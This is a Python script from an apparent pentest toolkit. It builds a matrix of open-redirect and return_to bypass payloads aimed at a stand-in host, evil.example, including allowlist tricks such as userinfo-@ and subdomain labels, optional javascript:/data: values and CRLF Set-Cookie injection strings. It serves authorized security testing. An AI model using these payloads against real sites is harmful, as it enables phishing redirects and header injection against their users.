#!/usr/bin/env python3
"""redirect_matrix.py -- generate the open-redirect / return_to bypass test matrix for one target.

The gap it closes: a redirect/`return_to` parameter was tested by hand with ~6 ad-hoc curl commands per
engagement (absolute URL, protocol-relative, backslash, encoded, userinfo-@, ...). This turns that into a
single deterministic invocation: given a target URL + the redirect parameter, it emits every bypass
family -- across the placements a `return_to` can ride (query param, path, header, cookie) -- as concrete
test cases, each tagged with its mechanism (server-3xx / client-sink / CRLF) and whether it targets an
allowlist check.

It composes with the existing tools, it does not replace them:
  * `redirect_candidates.py` finds WHERE a redirect param is (host, route, param).
  * THIS says WHAT to send there (the payload x placement matrix).
  * the `open-redirect` skill CONFIRMS a landed external redirect (its refs/redirect_payloads.md is the
    source catalog these families mirror), driving each case through the authed session (`redstrike
    session`) for a POST-AUTH return_to.
  * CRLF cases defer to `crlf-injection`; `javascript:`/`data:` cases defer to `xss-dom`.

It NEVER sends a request (deterministic generator). Point `--attacker` at YOUR controlled/OOB landing
host; the success oracle is "the response Location (or a client navigation) lands on the attacker host."

Stdlib only. `python scripts/redirect_matrix.py --selftest` runs the no-network self-test.
"""
from __future__ import annotations

import argparse
import json
import sys
from urllib.parse import parse_qsl, urlsplit, urlunsplit

# The record schema the open-redirect skill writes to redirect_tests.jsonl — emitted so the executor can
# log a confirmed case directly.
RECORD_SCHEMA = ["param", "payload", "mechanism", "landed_host", "external", "bypassed_allowlist"]

MECH_SERVER = "server-3xx"       # confirmed by a Location header whose host == the attacker host
MECH_CLIENT = "client-sink"      # confirmed by a client-side navigation (hand to xss-dom)
MECH_CRLF = "crlf"               # header injection via the Location param (hand to crlf-injection)


def _families(attacker: str, legit: str, *, include_client: bool, include_crlf: bool) -> list:
    """The payload families (mirroring skills/open-redirect/refs/redirect_payloads.md), parameterized on
    the attacker landing host and the app's own allowlisted host. Each: {label, value, mechanism,
    bypasses_allowlist}. PURE."""
    a, h = attacker, legit
    base = [
        ("absolute", f"https://{a}", MECH_SERVER, False),
        ("scheme-relative", f"//{a}", MECH_SERVER, False),
        ("triple-slash", f"///{a}", MECH_SERVER, False),
        ("backslash", f"/\\{a}", MECH_SERVER, False),
        ("mixed-slash", f"/\\/\\{a}", MECH_SERVER, False),
        ("single-slash-scheme", f"https:/{a}", MECH_SERVER, False),
        ("no-slash-scheme", f"https:{a}", MECH_SERVER, False),
    ]
    encoded = [
        ("encoded-slashes", f"%2f%2f{a}", MECH_SERVER, False),
        ("encoded-backslash", f"%5c{a}", MECH_SERVER, False),
        ("tab-after-slash", f"/%09/{a}", MECH_SERVER, False),
        ("dot-seg-after-host", f"//{a}/%2e%2e", MECH_SERVER, False),
    ]
    allowlist = [
        ("userinfo-at", f"https://{h}@{a}/", MECH_SERVER, True),
        ("encoded-at", f"https://{h}%40{a}/", MECH_SERVER, True),
        ("host-in-path", f"https://{a}/{h}", MECH_SERVER, True),
        ("host-in-query", f"https://{a}/?x={h}", MECH_SERVER, True),
        ("host-in-fragment", f"https://{a}/#{h}", MECH_SERVER, True),
        ("scheme-rel-userinfo", f"//{h}@{a}", MECH_SERVER, True),
        ("subdomain-label", f"https://{h}.{a}/", MECH_SERVER, True),
        ("missing-dot", f"https://{h}{a}/", MECH_SERVER, True),
        ("scheme-downgrade", f"http://{h}/", MECH_SERVER, True),
    ]
    out = base + encoded + allowlist
    if include_client:
        out += [
            ("js-scheme", "javascript:/*rs-benign-marker*/void(0)", MECH_CLIENT, False),
            ("data-scheme", "data:text/html,rs-benign-marker", MECH_CLIENT, False),
        ]
    if include_crlf:
        out += [
            ("crlf-header-canary", "/%0d%0aX-RS:%20canary", MECH_CRLF, False),
            ("crlf-set-cookie", f"https://{a}%0d%0aSet-Cookie:%20rs=1", MECH_CRLF, False),
        ]
    return [{"label": lbl, "value": val, "mechanism": mech, "bypasses_allowlist": byp}
            for (lbl, val, mech, byp) in out]


def _set_query_raw(url: str, param: str, raw_value: str) -> str:
    """Return `url` with `param=raw_value` in the query (RAW — the payload is sent literally, not percent-
    encoded, because the slash/scheme obfuscation is the point). Any existing same-named param is dropped;
    other params are preserved. PURE."""
    parts = urlsplit(url)
    kept = [f"{k}={v}" for k, v in parse_qsl(parts.query, keep_blank_values=True) if k != param]
    kept.append(f"{param}={raw_value}")
    return urlunsplit((parts.scheme, parts.netloc, parts.path or "/", "&".join(kept), ""))


def _append_path(url: str, raw_value: str) -> str:
    parts = urlsplit(url)
    path = (parts.path or "/").rstrip("/") + "/" + raw_value.lstrip("/")
    return urlunsplit((parts.scheme, parts.netloc, path, "", ""))


def build_matrix(url: str, param: str, *, attacker: str = "evil.example", legit: str | None = None,
                 placements=("query",), header_name: str | None = None, cookie_name: str | None = None,
                 include_client: bool = False, include_crlf: bool = False) -> dict:
    """Build the full test matrix. `placements` subset of {query, path, header, cookie}. The header/cookie
    placements emit a directive (name + raw value) rather than a URL, since the payload rides a header /
    cookie there. PURE."""
    if not url or "://" not in url:
        raise ValueError("--url must be an absolute target URL (scheme://host/...)")
    legit = legit or (urlsplit(url).hostname or "")
    fams = _families(attacker, legit, include_client=include_client, include_crlf=include_crlf)
    hdr = header_name or param
    ck = cookie_name or param
    cases = []
    for fam in fams:
        for placement in placements:
            case = {
                "label": fam["label"], "param": param, "payload": fam["value"],
                "mechanism": fam["mechanism"], "bypasses_allowlist": fam["bypasses_allowlist"],
                "placement": placement, "external": True,
            }
            if placement == "query":
                case["test_url"] = _set_query_raw(url, param, fam["value"])
            elif placement == "path":
                case["test_url"] = _append_path(url, fam["value"])
            elif placement == "header":
                case["header"] = f"{hdr}: {fam['value']}"
            elif placement == "cookie":
                case["cookie"] = f"{ck}={fam['value']}"
            else:
                raise ValueError(f"unknown placement {placement!r} (query/path/header/cookie)")
            cases.append(case)
    return {
        "target": url, "param": param, "attacker_host": attacker, "legit_host": legit,
        "placements": list(placements), "case_count": len(cases), "cases": cases,
        "record_schema": RECORD_SCHEMA,
        "oracle": (f"CONFIRM a case only when the response Location (server-3xx) or a client navigation "
                   f"lands on '{attacker}' — send each through the authed session (redstrike session) for "
                   f"a post-auth return_to; log the lowest-strength landing payload. CRLF cases -> "
                   f"crlf-injection; javascript:/data: -> xss-dom."),
    }


# --------------------------------------------------------------------------- CLI
_ALL_PLACEMENTS = ("query", "path", "header", "cookie")


def main(argv=None) -> int:
    ap = argparse.ArgumentParser(
        prog="redirect_matrix.py",
        description="Generate the open-redirect / return_to bypass test matrix (payload x placement) for "
                    "one target+param. Deterministic; sends nothing. Point --attacker at your OOB host.")
    ap.add_argument("--url", help="absolute target URL (the redirect/login endpoint), e.g. "
                    "https://app.example.com/login")
    ap.add_argument("--param", default="returnTo", help="the redirect parameter name (default: returnTo)")
    ap.add_argument("--attacker", default="evil.example", help="your controlled/OOB landing host")
    ap.add_argument("--legit", help="the app's own allowlisted host (default: the --url host)")
    ap.add_argument("--placement", choices=(*_ALL_PLACEMENTS, "all"), action="append",
                    help="where the payload rides (repeatable; default: query). 'all' = query+path+header+cookie")
    ap.add_argument("--header-name", dest="header_name", help="header name for the header placement "
                    "(default: the param name)")
    ap.add_argument("--cookie-name", dest="cookie_name", help="cookie name for the cookie placement "
                    "(default: the param name)")
    ap.add_argument("--include-client", action="store_true", dest="include_client",
                    help="also emit javascript:/data: client-sink payloads (defer to xss-dom)")
    ap.add_argument("--include-crlf", action="store_true", dest="include_crlf",
                    help="also emit CRLF header-injection payloads (defer to crlf-injection)")
    ap.add_argument("--json", action="store_true", dest="as_json", help="JSON output")
    ap.add_argument("--selftest", action="store_true", help="run the no-network self-test (CI)")
    args = ap.parse_args(argv)
    if args.selftest:
        return selftest()
    if not args.url:
        ap.error("--url is required (or --selftest)")

    placements = args.placement or ["query"]
    if "all" in placements:
        placements = list(_ALL_PLACEMENTS)
    placements = tuple(dict.fromkeys(placements))        # dedupe, keep order
    try:
        res = build_matrix(args.url, args.param, attacker=args.attacker, legit=args.legit,
                           placements=placements, header_name=args.header_name,
                           cookie_name=args.cookie_name, include_client=args.include_client,
                           include_crlf=args.include_crlf)
    except ValueError as e:
        print(f"[!] {e}", file=sys.stderr)
        return 2

    if args.as_json:
        print(json.dumps(res, indent=2, sort_keys=True))
        return 0
    print(f"target {res['target']}  param={res['param']}  attacker={res['attacker_host']}  "
          f"legit={res['legit_host']}  cases={res['case_count']}")
    for c in res["cases"]:
        tag = "ALLOWLIST-BYPASS" if c["bypasses_allowlist"] else c["mechanism"]
        loc = c.get("test_url") or c.get("header") or c.get("cookie")
        print(f"  [{c['placement']:6}] {c['label']:22} ({tag}): {loc}")
    print(f"oracle: {res['oracle']}")
    return 0


# --------------------------------------------------------------------------- selftest (no network)
def selftest() -> int:
    res = build_matrix("https://app.example.com/login?next=/home", "returnTo",
                        attacker="evil.example", placements=("query",))
    assert res["legit_host"] == "app.example.com"        # defaulted from the URL
    labels = {c["label"] for c in res["cases"]}
    for expect in ("absolute", "scheme-relative", "backslash", "encoded-slashes", "userinfo-at",
                   "host-in-path", "subdomain-label", "scheme-downgrade"):
        assert expect in labels, f"missing family {expect}"
    # client/CRLF excluded by default
    assert "js-scheme" not in labels and "crlf-header-canary" not in labels
    # the query placement injects the RAW payload and preserves the pre-existing param
    url_case = next(c for c in res["cases"] if c["label"] == "scheme-relative")
    assert url_case["test_url"] == "https://app.example.com/login?next=/home&returnTo=//evil.example", \
        url_case["test_url"]
    # an existing same-named param is replaced, not duplicated
    r2 = build_matrix("https://h/x?returnTo=orig", "returnTo", placements=("query",))
    abs_case = next(c for c in r2["cases"] if c["label"] == "absolute")
    assert abs_case["test_url"].count("returnTo=") == 1 and "orig" not in abs_case["test_url"]
    # userinfo bypass embeds the legit host as userinfo of the attacker host
    ui = next(c for c in res["cases"] if c["label"] == "userinfo-at")
    assert ui["payload"] == "https://app.example.com@evil.example/" and ui["bypasses_allowlist"]
    # placements: header + cookie emit directives, not URLs
    rp = build_matrix("https://h/x", "returnTo", placements=("header", "cookie"),
                      header_name="X-Return-To", cookie_name="rt")
    hdr = next(c for c in rp["cases"] if c["placement"] == "header" and c["label"] == "absolute")
    assert hdr["header"] == "X-Return-To: https://evil.example" and "test_url" not in hdr
    ck = next(c for c in rp["cases"] if c["placement"] == "cookie" and c["label"] == "absolute")
    assert ck["cookie"] == "rt=https://evil.example"
    # path placement builds a path-appended URL
    rpath = build_matrix("https://h/go", "u", placements=("path",))
    pth = next(c for c in rpath["cases"] if c["label"] == "scheme-relative")
    assert pth["test_url"].startswith("https://h/go/"), pth["test_url"]
    # opt-ins add the client + CRLF families, tagged by mechanism
    ric = build_matrix("https://h/x", "u", placements=("query",), include_client=True, include_crlf=True)
    mech = {c["label"]: c["mechanism"] for c in ric["cases"]}
    assert mech.get("js-scheme") == MECH_CLIENT and mech.get("crlf-header-canary") == MECH_CRLF
    # 'all' placements multiply the families across 4 placements
    rall = build_matrix("https://h/x", "u", placements=_ALL_PLACEMENTS)
    assert rall["case_count"] == 4 * len(res["cases"])
    # a non-absolute URL is rejected
    try:
        build_matrix("/relative/only", "u")
        raise AssertionError("a relative URL must be rejected")
    except ValueError:
        pass
    assert res["record_schema"] == RECORD_SCHEMA

    print("redirect_matrix.py selftest: OK (payload families, raw query injection, param replace, "
          "userinfo/allowlist bypass, header/cookie/path placements, client+CRLF opt-ins, 'all')")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
